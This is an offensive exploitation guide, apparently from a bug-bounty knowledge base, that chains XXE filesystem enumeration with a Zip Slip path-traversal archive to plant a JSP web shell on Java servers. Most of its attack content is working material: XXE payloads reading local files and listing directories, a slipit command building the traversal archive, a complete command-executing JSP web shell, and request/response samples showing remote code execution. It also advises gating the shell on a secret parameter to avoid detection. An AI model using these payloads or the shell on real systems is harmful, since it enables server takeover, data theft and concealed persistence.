# XXE + Zip Slip Chain to Web Shell Deployment

## Overview

Applications accepting archive-based custom file formats (ZIP, JAR, WAR, APK) containing XML manifests are often vulnerable to compounding weaknesses: XXE in XML parser + path-traversal (Zip Slip) in archive extractor. XXE enumerates server filesystem to locate writable web-accessible paths; Zip Slip overwrites file at that path with web shell → RCE. Java apps particularly susceptible — both vulnerabilities enabled by insecure defaults.

## Indicators of Vulnerability

- App accepts archive uploads (ZIP, JAR, WAR, APK, CPIO, TAR) or custom ZIP-based formats
- Uploaded archive extracted server-side before processing
- App parses XML from within archive (manifests, configs, descriptors)
- XML parsing results reflected in server response
- Extracted content served by web server
- Java tech stack
- Archive entry names not normalized before extraction

## Variant 1: XXE Filesystem Enumeration then Zip Slip Shell Write

### Exploitation Methodology

**Phase 1 — Confirm XXE in XML manifest**

Test local file entities before remote (HTTP/FTP). Outbound network connections often blocked; local XXE works even when remote fails.

1. Test non-system entity:
```xml
<?xml version="1.0"?>
<!DOCTYPE title [<!ENTITY test "hello">]>
<packageinfo>
    <title>&test;</title>
    <author>John Doe</author>
</packageinfo>
```

2. Test local file read:
```xml
<?xml version="1.0"?>
<!DOCTYPE title [<!ENTITY xxe SYSTEM 'file:///etc/hosts'>]>
<packageinfo>
    <title>&xxe;</title>
    <author>John Doe</author>
</packageinfo>
```

3. Test remote entity (expect to fail if egress filtered — not conclusive):
```xml
<?xml version="1.0"?>
<!DOCTYPE title [<!ENTITY xxe SYSTEM 'https://collaborator.example.com/xxe'>]>
<packageinfo>
    <title>&xxe;</title>
</packageinfo>
```

**Phase 2 — Enumerate filesystem to find writable web-accessible path**

Java's `file://` scheme with trailing slash returns directory listing:

```xml
<?xml version="1.0"?>
<!DOCTYPE title [<!ENTITY xxe SYSTEM 'file:///home/web/resources/templates/'>]>
<packageinfo>
    <title>&xxe;</title>
</packageinfo>
```

Iterate: `file:///`, `file:///home/`, `file:///home/web/` until web root found. Map discovered JSP files to public URLs:
- `/home/web/resources/templates/sitemap.jsp` → `https://target.example.com/sitemap`

**Phase 3 — Craft traversal archive**

```bash
# install: pip3 install slipit

slipit out.zip webshell.jsp \
    --depth 6 \
    --prefix "home/web/resources/templates/"
```

Entry name produced: `../../../../../../home/web/resources/templates/sitemap.jsp`

**Phase 4 — Web shell payload**

```jsp
<%@ page import="java.util.*,java.io.*"%>
<%
    if (request.getParameter("secret_param") != null) {
        out.println("Command: " + request.getParameter("secret_param") + "<BR>");
        Process p = Runtime.getRuntime().exec(request.getParameter("secret_param"));
        InputStream in = p.getInputStream();
        DataInputStream dis = new DataInputStream(in);
        String disr = dis.readLine();
        while (disr != null) {
            out.println(disr);
            disr = dis.readLine();
        }
    }
%>
<!-- Original sitemap page content preserved below -->
```

**Phase 5 — Upload and trigger**

1. Bundle traversal ZIP as expected custom file format.
2. Upload to app's file upload endpoint.
3. Access: `https://target.example.com/sitemap?secret_param=whoami`

### Example Requests and Responses

**XXE local file read:**
```http
HTTP/1.1 200 OK
Content-Type: application/json

{
  "title": "127.0.0.1 localhost\n::1 localhost ip6-localhost\n...",
  "author": "John Doe"
}
```

**Directory listing:**
```http
{
  "title": "sitemap.jsp\nindex.jsp\nerror.jsp\n..."
}
```

**Shell execution:**
```http
GET /sitemap?secret_param=id HTTP/1.1

HTTP/1.1 200 OK
Command: id<BR>
uid=1000(web) gid=1000(web) groups=1000(web)
```

## Validation and Impact Demonstration

- CONFIRM: Upload manifest w/ `file:///etc/hosts` entity; confirm contents in response.
- ESCALATE: Walk filesystem via directory listing XXE to identify JSP file at known URL.
- EXPLOIT: `slipit` traversal archive targeting discovered JSP. Upload. Java extractor writes shell.
- POC: `GET /sitemap?secret_param=id`, `GET /sitemap?secret_param=env`

**Severity: P1** — low-privilege upload → server-side RCE via web shell deployment.

## Key Takeaways

- Java apps: XXE enabled by default in XML parsers; no standard safe ZIP extraction → common copy-paste vulnerable patterns.
- Always test local XXE before concluding absent — outbound HTTP often blocked.
- Zip Slip spans ZIP, TAR, JAR, WAR, CPIO, APK.
- XXE provides precise overwrite path, making Zip Slip reliable even w/ non-standard web root.
- Preserve original file content in shell payload, gate on secret param to avoid detection.
